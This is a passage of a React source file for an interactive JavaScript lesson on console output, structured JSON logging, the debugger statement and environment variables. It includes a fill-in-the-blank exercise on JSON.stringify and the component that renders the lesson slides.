      '📦 dotenv: loads .env file into process.env - industry standard for local dev',
      '✅ requireEnv() pattern: fail fast if a required variable is missing on startup',
    ],
    tip: 'Secrets (API keys, passwords, JWT secrets) must NEVER be hardcoded in source code or committed to git. The standard workflow: (1) Create a .env file with your secrets locally. (2) Add .env to .gitignore so it\'s never committed. (3) Use dotenv to load them in development. (4) In production (CI/CD, cloud platforms), set environment variables through the platform\'s secret management (AWS Secrets Manager, GitHub Secrets, Railway Variables, Vercel Environment Variables). The code always reads from process.env regardless of environment.',
  },
  {
    type: 'theory',
    title: 'JSON Output and Structured Logging 📋',
    text: 'In production applications, logs are parsed by monitoring systems - plain console.log text is hard to search and filter. Structured JSON logging is the industry standard.\n\nJSON.stringify() for output:\n  const user = { name: "Alice", id: 1, roles: ["admin"] };\n  console.log(JSON.stringify(user));\n  // → {"name":"Alice","id":1,"roles":["admin"]}\n\n  // Pretty-print with indentation:\n  console.log(JSON.stringify(user, null, 2));\n  // → {\n  //     "name": "Alice",\n  //     "id": 1,\n  //     "roles": ["admin"]\n  //   }\n\n  // replacer: filter or transform keys:\n  const log = { user: "Alice", password: "secret" };\n  console.log(JSON.stringify(log, (key, val) => {\n      if (key === "password") return "[REDACTED]";\n      return val;\n  }));\n  // → {"user":"Alice","password":"[REDACTED]"}\n\n  // Select specific keys:\n  console.log(JSON.stringify(user, ["name", "id"]));\n  // → {"name":"Alice","id":1}  (roles omitted)\n\nHandling what JSON.stringify() cannot serialize:\n  JSON.stringify(undefined)       → undefined (not a string!)\n  JSON.stringify(function(){})    → undefined\n  JSON.stringify(Symbol())        → undefined\n  JSON.stringify(NaN)             → "null"\n  JSON.stringify(Infinity)        → "null"\n  JSON.stringify(new Date())      → "\"2024-01-15T10:30:00.000Z\""\n  JSON.stringify(new Map())       → "{}"\n\n  // Circular references:\n  const obj = {}; obj.self = obj;\n  JSON.stringify(obj);  // TypeError: circular structure\n  // Fix: use structuredClone first, or a cycle-handling library\n\nStructured log format:\n  function log(level, message, data = {}) {\n      console.log(JSON.stringify({\n          timestamp: new Date().toISOString(),\n          level,\n          message,\n          ...data,\n      }));\n  }\n  log("info", "User logged in", { userId: 123, ip: "192.168.1.1" });\n  // → {"timestamp":"2024-01-15T10:30:00.000Z","level":"info","message":"User logged in","userId":123,"ip":"192.168.1.1"}',
    bullets: [
      '📋 JSON.stringify(obj, null, 2): pretty-print with 2-space indent for readability',
      '🔒 Replacer function: transform/redact sensitive fields before logging',
      '⚠️  JSON.stringify cannot handle: undefined, functions, Symbols, circular refs, Map/Set',
      '🏭 Production logs: structured JSON → searchable by monitoring tools (Datadog, etc.)',
    ],
    tip: 'JSON.stringify(NaN) and JSON.stringify(Infinity) both return "null" - not an error. This silently changes your data. If you\'re serializing numbers that could be NaN or Infinity (from division, Math operations, parseFloat failures), validate them first: if (!isFinite(value)) throw new Error("Cannot serialize non-finite number"). Similarly, JSON.stringify(new Map()) returns "{}" - Maps are not natively JSON-serializable. Convert with: JSON.stringify([...map]) (array of [key, value] pairs) or Object.fromEntries(map).',
  },
  {
    type: 'theory',
    title: 'The debugger Statement and DevTools Integration 🔬',
    text: 'The debugger statement is a powerful built-in way to pause JavaScript execution and open the browser\'s debugger - no setup required.\n\nThe debugger statement:\n  function computeTotal(items) {\n      let total = 0;\n      for (const item of items) {\n          debugger;  // execution pauses here when DevTools is open\n          total += item.price * item.quantity;\n      }\n      return total;\n  }\n  // When DevTools is open → opens debugger panel, pauses at this line\n  // When DevTools is CLOSED → debugger is completely ignored\n\nWhat you can do when paused:\n  • Inspect all variables in current scope\n  • Step over (F10): execute current line, move to next\n  • Step into (F11): enter the called function\n  • Step out (Shift+F11): finish current function, return to caller\n  • Continue (F8): run until next breakpoint\n  • Evaluate expressions in Console while paused\n  • See full call stack\n  • Watch specific variables\n  • Edit variable values mid-execution\n\nConditional debugging:\n  // debugger in a condition:\n  if (item.price < 0) {\n      debugger;  // only pause for invalid prices\n  }\n\n  // Or use DevTools breakpoints directly - right-click gutter in Sources tab\n  // Conditional breakpoints: right-click breakpoint → "Edit breakpoint"\n  // Logpoints: right-click → "Add logpoint" - like console.log without code\n\nSourceMaps - debugging transpiled code:\n  // When using TypeScript, Babel, or bundlers (Webpack/Vite),\n  // source maps map compiled code back to original source.\n  // DevTools automatically uses source maps when available.\n  // debugger statements work in original source with source maps.\n\nMemory profiling:\n  console.memory  // (Chrome) heapUsed, heapTotal, jsHeapSizeLimit\n  performance.mark("start");\n  // ... code ...\n  performance.mark("end");\n  performance.measure("operation", "start", "end");\n  console.log(performance.getEntriesByName("operation")[0].duration + "ms");',
    bullets: [
      '⏸️  debugger statement: pauses execution in DevTools - completely ignored when DevTools is closed',
      '🔍 While paused: inspect all scope variables, evaluate expressions, step through code',
      '🎯 Conditional: if (badCase) { debugger; } - only pause when interesting',
      '🗺️  Source maps: debug original TypeScript/ES6 source even in bundled output',
    ],
    tip: 'Logpoints (available in Chrome DevTools) are "console.log without code." Right-click a line number in Sources tab → Add logpoint → type an expression like "item price: " + item.price. The logpoint fires each time that line executes and prints to the console - without modifying your source code. This is invaluable when you can\'t easily add console.log (production-like environment, minified code, or when you don\'t want to commit debug code). Logpoints persist only in your browser session and leave no trace in your codebase.',
  },
  {
    type: 'fillblank',
    title: 'Your Turn! ✏️',
    instruction: 'When JSON.stringify() encounters NaN or Infinity, it outputs the string "__________" - silently changing the value. Always validate numbers before serializing them.',
    codeParts: ['// JSON.stringify edge cases with special number values:\nconst data = {\n    valid: 42,\n    notANumber: NaN,\n    infinite: Infinity,\n    negInfinite: -Infinity,\n    negative: -5,\n};\n\nconsole.log(JSON.stringify(data));\n// → {"valid":42,"notANumber":', ',"infinite":', ',"negInfinite":', ',"negative":-5}\n// NaN and Infinity become null silently!\n\n// Safe approach - validate before serializing:\nif (!isFinite(value)) {\n    throw new Error(`Cannot serialize non-finite value: ${value}`);\n}'],
    answer: 'null',
    tiles: ['null', 'NaN', 'undefined', '"NaN"'],
  },
  {
    type: 'theory',
    title: 'Console Tricks and Output Best Practices 🏆',
    text: 'Professional JavaScript developers use the console strategically. Here are the patterns that separate experts from beginners.\n\nQuick object snapshot at log time (browser):\n  const state = { count: 0 };\n  console.log(state);              // live reference - shows mutated state when expanded!\n  console.log({...state});         // shallow copy at log time - frozen snapshot\n  console.log(JSON.parse(JSON.stringify(state))); // deep copy snapshot\n  console.log(structuredClone(state));            // ES2022 deep copy - best option\n\nColor-coded logging in Node.js:\n  // ANSI escape codes for terminal color:\n  const RED   = "\\x1b[31m";\n  const GREEN = "\\x1b[32m";\n  const YELLOW = "\\x1b[33m";\n  const RESET = "\\x1b[0m";\n  console.log(`${GREEN}✓ Success${RESET}`);\n  console.log(`${RED}✗ Error${RESET}`);\n  console.log(`${YELLOW}⚠ Warning${RESET}`);\n  // Or use the chalk library: chalk.green("Success")\n\nProgress indicators:\n  process.stdout.write("\\r");  // carriage return - go to line start\n  for (let i = 0; i <= 100; i++) {\n      process.stdout.write(`\\rProgress: ${i}%`);\n      // Overwrites same line each iteration\n  }\n  console.log("\\nDone!");\n\nRemoving logs before production:\n  // Bad: scattered console.log everywhere\n  // Good: use a logging library with levels (winston, pino)\n  // Best: use an environment check:\n  const debug = (...args) => {\n      if (process.env.NODE_ENV !== "production") {\n          console.log("[DEBUG]", ...args);\n      }\n  };\n\n  // Or configure bundler (Vite/Webpack) to strip console.log in production builds\n\nOutput to a file from Node.js:\n  import { createWriteStream } from "fs";\n  const logStream = createWriteStream("app.log", { flags: "a" }); // append\n  logStream.write(JSON.stringify({ time: Date.now(), msg: "Started" }) + "\\n");',
    bullets: [
      '📸 Snapshot: console.log(structuredClone(obj)) - frozen deep copy at log time',
      '🎨 Terminal colors: ANSI codes or chalk library - colored Node.js output',
      '📺 Progress: process.stdout.write("\\r...") - overwrite current line',
      '🚫 Strip debug logs: environment check or bundler tree-shaking before production',
    ],
    tip: 'The logging library pino is the fastest production logger for Node.js - it writes structured JSON at extremely high throughput with minimal overhead. Unlike console.log(), pino supports log levels, child loggers (add context to all logs from a request), and ships logs asynchronously. For serious Node.js applications: const logger = pino(); logger.info({ userId }, "User logged in") - this outputs a well-formed JSON object that monitoring tools can parse, filter, and alert on. console.log() is for development; a real logger is for production.',
  },
  {
    type: 'complete',
    title: 'Lesson Complete! 🎉',
    text: 'Outstanding - you\'ve mastered Input, Output, and the Console at full depth!\n\n✅ The console object - browser DevTools vs Node.js streams; live references in browser\n✅ console.log() deep dive - multiple args, { shorthand }, spread, live reference warning\n✅ printf-style formatting - %s, %d, %f, %o, %O, %c with CSS styling in browser\n✅ All 20+ console methods - log/info/warn/error/debug/dir/table/group/time/count/assert/trace/clear\n✅ console.table() - array of objects as table, column filtering, sortable in DevTools\n✅ console.group() + console.time() + console.count() - grouping, timing, counting\n✅ console.assert() - only logs when condition is FALSE, includes stack trace\n✅ DOM output - document.write (never use), textContent (safe), innerHTML (XSS risk), createElement\n✅ innerHTML vs textContent vs innerText - differences, security, performance\n✅ alert/prompt/confirm - blocking dialogs, prompt always returns string or null, modern <dialog>\n✅ DOM input - input.value, checkbox.checked, radio buttons, select, FileReader\n✅ URL parameters - URLSearchParams.get/getAll/has/set, window.location breakdown\n✅ Node.js stdout/stderr - console.log→stdout, console.error→stderr, process.exit()\n✅ readline module - createInterface, question callback, readline/promises async/await\n✅ rl.close() - required to prevent Node.js from hanging\n✅ process.env - always strings, .env files, dotenv, requireEnv() fail-fast pattern\n✅ JSON output - JSON.stringify(obj, replacer, indent), null for NaN/Infinity, circular refs\n✅ debugger statement - pauses in DevTools, ignored when DevTools closed, source maps\n✅ Console best practices - structuredClone snapshots, ANSI colors, progress bars, strip logs',
  },
];

function CodeDisplay({ slide, selected, feedback }) {
  if (slide.type !== 'fillblank') return null;
  const parts = slide.codeParts;
  const blankColor = feedback === 'correct' ? '#4ade80'
    : feedback === 'wrong' ? '#f87171'
    : selected ? '#fde047' : '#94a3b8';
  const borderColor = feedback === 'correct' ? '#4ade80'
    : feedback === 'wrong' ? '#f87171'
    : '#eab308';

  return (
    <div style={{
      background: '#1e1a00', borderRadius: 14, padding: '1.25rem 1.5rem',
      marginBottom: '1.5rem', fontFamily: "'Fira Code','Courier New',monospace",
      fontSize: '0.88rem', lineHeight: 1.8,
      boxShadow: '0 4px 20px rgba(0,0,0,0.2)', whiteSpace: 'pre-wrap',
    }}>
      {parts.map((part, i) => {
        if (i === parts.length - 1) {
          return <span key={i} style={{ color: '#fef9c3' }}>{part}</span>;
        }
        return (
          <span key={i}>
            <span style={{ color: '#fef9c3' }}>{part}</span>
            <span style={{
              display: 'inline-block', minWidth: 72, padding: '1px 10px',
              borderBottom: `2.5px solid ${borderColor}`,
              color: blankColor, fontWeight: 700, textAlign: 'center',
              transition: 'color 0.2s, border-color 0.2s', verticalAlign: 'middle',
            }}>
              {selected || '       '}
            </span>
          </span>
        );
      })}
    </div>
  );
}

export default function JSConsoleIOLessonPage() {
  const navigate = useNavigate();
  const [slideIdx, setSlideIdx] = useState(0);
  const [hearts, setHearts] = useState(MAX_HEARTS);
  const [selected, setSelected] = useState(null);
  const [feedback, setFeedback] = useState(null);
  const [sliding, setSliding] = useState(false);
  const [slideOut, setSlideOut] = useState(false);

  const slide = SLIDES[slideIdx];
  const progress = Math.round((slideIdx / (SLIDES.length - 1)) * 100);

  function goNext() {
    setSlideOut(true);
    setSliding(true);
    setTimeout(() => {
      setSlideIdx(i => i + 1);
      setSelected(null);
      setFeedback(null);
      setSlideOut(false);
      window.scrollTo(0, 0);
      setTimeout(() => setSliding(false), 320);
    }, 280);
  }

  function checkAnswer() {
    if (!selected || feedback) return;
    if (selected === slide.answer) {
      setFeedback('correct');
      setTimeout(goNext, 1000);
    } else {
      setFeedback('wrong');
      setHearts(h => Math.max(0, h - 1));
      setTimeout(() => { setFeedback(null); setSelected(null); }, 900);
    }
  }

  const contentStyle = {
    transition: 'opacity 0.28s ease, transform 0.28s ease',
    opacity: sliding ? 0 : 1,
    transform: sliding ? (slideOut ? 'translateX(-32px)' : 'translateX(32px)') : 'translateX(0)',
  };

  const accentColor = '#eab308';
  const accentDark = '#a16207';
  const accentLight = '#fefce8';
  const accentBorder = '#fde68a';

  return (
    <div style={{ minHeight: '100vh', background: '#fffdf0', fontFamily: "'Plus Jakarta Sans',sans-serif", display: 'flex', flexDirection: 'column' }}>

      <header style={{
        background: '#fff', borderBottom: '1px solid #e5e7eb',
        padding: '0.7rem 1.2rem', display: 'flex', alignItems: 'center', gap: '0.9rem',
        position: 'sticky', top: 0, zIndex: 10, boxShadow: '0 1px 4px rgba(0,0,0,0.06)',
      }}>
        <Link to="/courses/cs/javascript" style={{ color: accentDark, fontWeight: 700, textDecoration: 'none', fontSize: '1.2rem', lineHeight: 1, flexShrink: 0 }}>✕</Link>
        <div style={{ flex: 1, height: 12, background: '#e5e7eb', borderRadius: 999, overflow: 'hidden' }}>
          <div style={{ height: '100%', width: `${progress}%`, background: `linear-gradient(90deg,${accentColor},${accentDark})`, borderRadius: 999, transition: 'width 0.45s ease' }} />
        </div>
        <div style={{ display: 'flex', gap: 3, flexShrink: 0 }}>
          {Array.from({ length: MAX_HEARTS }, (_, i) => (
            <span key={i} style={{ fontSize: '1.05rem', opacity: i < hearts ? 1 : 0.18, transition: 'opacity 0.3s' }}>❤️</span>
          ))}
        </div>
      </header>

      <main style={{ flex: 1, maxWidth: 640, margin: '0 auto', width: '100%', padding: '2rem 1.5rem 2.5rem', display: 'flex', flexDirection: 'column', ...contentStyle }}>

        <div style={{ fontSize: '0.72rem', fontWeight: 700, color: '#94a3b8', letterSpacing: '0.08em', textTransform: 'uppercase', marginBottom: '0.6rem' }}>
          {slide.type === 'complete' ? 'Complete' : `Step ${slideIdx + 1} of ${SLIDES.length}`}
        </div>

        <h2 style={{ fontSize: '1.55rem', fontWeight: 800, color: '#0f172a', margin: '0 0 0.75rem', letterSpacing: '-0.02em', lineHeight: 1.2 }}>
          {slide.title}
        </h2>

        {slide.instruction && (
          <p style={{ fontSize: '1rem', color: '#475569', margin: '0 0 1.25rem', lineHeight: 1.65 }}>
            {slide.instruction}
          </p>
        )}

        {slide.text && (
          <p style={{ fontSize: '0.94rem', color: '#334155', margin: '0 0 1.2rem', lineHeight: 1.82, whiteSpace: 'pre-line' }}>
            {slide.text}
          </p>
        )}

        {slide.bullets && (
          <ul style={{ margin: '0 0 1.2rem', padding: 0, listStyle: 'none', display: 'flex', flexDirection: 'column', gap: '0.5rem' }}>
            {slide.bullets.map((b, i) => (
              <li key={i} style={{
                fontSize: '0.89rem', color: '#334155', lineHeight: 1.55,
                background: accentLight, borderRadius: 10,
                padding: '0.55rem 0.9rem',
                borderLeft: `3px solid ${accentColor}`,
              }}>
                {b}
              </li>
            ))}
          </ul>
        )}

        {slide.tip && (
          <div style={{
            background: accentLight, border: `1.5px solid ${accentBorder}`,
            borderRadius: 12, padding: '0.75rem 1rem',
            marginBottom: '1.2rem', display: 'flex', gap: '0.6rem', alignItems: 'flex-start',
          }}>
            <span style={{ fontSize: '1rem', flexShrink: 0, marginTop: 2 }}>💡</span>
            <p style={{ margin: 0, fontSize: '0.88rem', color: '#713f12', lineHeight: 1.65 }}>{slide.tip}</p>
          </div>
        )}

        {slide.codeParts && (
          <CodeDisplay slide={slide} selected={selected} feedback={feedback} />
        )}

        {feedback && (
          <div style={{
            padding: '0.75rem 1rem', borderRadius: 12, marginBottom: '1rem',
            background: feedback === 'correct' ? '#dcfce7' : '#fee2e2',
            color: feedback === 'correct' ? '#166534' : '#991b1b',
            fontWeight: 700, fontSize: '0.92rem',
            display: 'flex', alignItems: 'center', gap: '0.5rem',
            border: `1.5px solid ${feedback === 'correct' ? '#bbf7d0' : '#fecaca'}`,
          }}>
            {feedback === 'correct' ? '✅ Correct! Well done!' : '❌ Not quite - try again!'}
          </div>
        )}

        {slide.type === 'fillblank' && (
          <div style={{ display: 'flex', flexWrap: 'wrap', gap: '0.6rem', marginBottom: '1.75rem' }}>
            {slide.tiles.map(tile => {
              const isSelected = selected === tile;
              return (
                <button
                  key={tile}
                  style={{
                    padding: '0.6rem 1.15rem', borderRadius: 10,
                    border: `2px solid ${isSelected ? accentColor : '#e2e8f0'}`,
                    background: isSelected ? accentLight : '#fff',
                    color: isSelected ? accentDark : '#1e293b',
                    fontWeight: 700, fontSize: '0.93rem', cursor: 'pointer',
                    boxShadow: isSelected ? `0 0 0 3px rgba(234,179,8,0.2)` : '0 2px 4px rgba(0,0,0,0.06)',
                    transition: 'all 0.15s ease',
                    transform: isSelected ? 'scale(1.05)' : 'scale(1)',
                    fontFamily: "'Fira Code',monospace",
                  }}
                  onClick={() => !feedback && setSelected(isSelected ? null : tile)}
                >
                  {tile}
                </button>
              );
            })}
          </div>
        )}

        <div style={{ flex: 1 }} />

        {slide.type === 'theory' && (
          <button
            style={{
              width: '100%', padding: '0.95rem',
              background: `linear-gradient(135deg,${accentColor},${accentDark})`,
              color: '#1a1a1a', border: 'none', borderRadius: 14,
              fontWeight: 800, fontSize: '1rem', cursor: 'pointer',
              boxShadow: `0 4px 0 #78350f, 0 6px 20px rgba(234,179,8,0.35)`,
              letterSpacing: '0.01em', fontFamily: 'inherit',
              transition: 'transform 0.1s',
            }}
            onClick={goNext}
            onMouseDown={e => e.currentTarget.style.transform = 'translateY(2px)'}
            onMouseUp={e => e.currentTarget.style.transform = ''}
          >
            Continue →
          </button>
        )}

        {slide.type === 'fillblank' && (
          <button
            style={{
              width: '100%', padding: '0.95rem',
              background: selected && !feedback ? `linear-gradient(135deg,${accentColor},${accentDark})` : '#e2e8f0',
              color: selected && !feedback ? '#1a1a1a' : '#94a3b8',
              border: 'none', borderRadius: 14,
              fontWeight: 800, fontSize: '1rem',
              cursor: selected && !feedback ? 'pointer' : 'default',
              boxShadow: selected && !feedback ? `0 4px 0 #78350f,0 6px 20px rgba(234,179,8,0.35)` : 'none',
              transition: 'all 0.2s ease', letterSpacing: '0.01em', fontFamily: 'inherit',
            }}
            onClick={checkAnswer}
            disabled={!selected || !!feedback}
          >
            Check Answer
          </button>
        )}

        {slide.type === 'complete' && (
          <div style={{ display: 'flex', flexDirection: 'column', gap: '0.75rem' }}>
            <div style={{
              background: accentLight,
              border: `1.5px solid ${accentBorder}`, borderRadius: 14,
              padding: '1rem 1.2rem', fontSize: '0.87rem', color: '#713f12',
              lineHeight: 1.78, whiteSpace: 'pre-line',
            }}>
              {slide.text}
            </div>
            <button
              style={{
                width: '100%', padding: '0.95rem',
                background: 'linear-gradient(135deg,#059669,#047857)',
                color: '#fff', border: 'none', borderRadius: 14,
                fontWeight: 800, fontSize: '1rem', cursor: 'pointer',
                boxShadow: '0 4px 0 #065f46,0 6px 20px rgba(5,150,105,0.3)',
                letterSpacing: '0.01em', fontFamily: 'inherit',
              }}
              onClick={() => navigate('/courses/cs/javascript')}
            >
              Back to JavaScript 🎉
            </button>
          </div>
        )}

      </main>
    </div>
  );
}
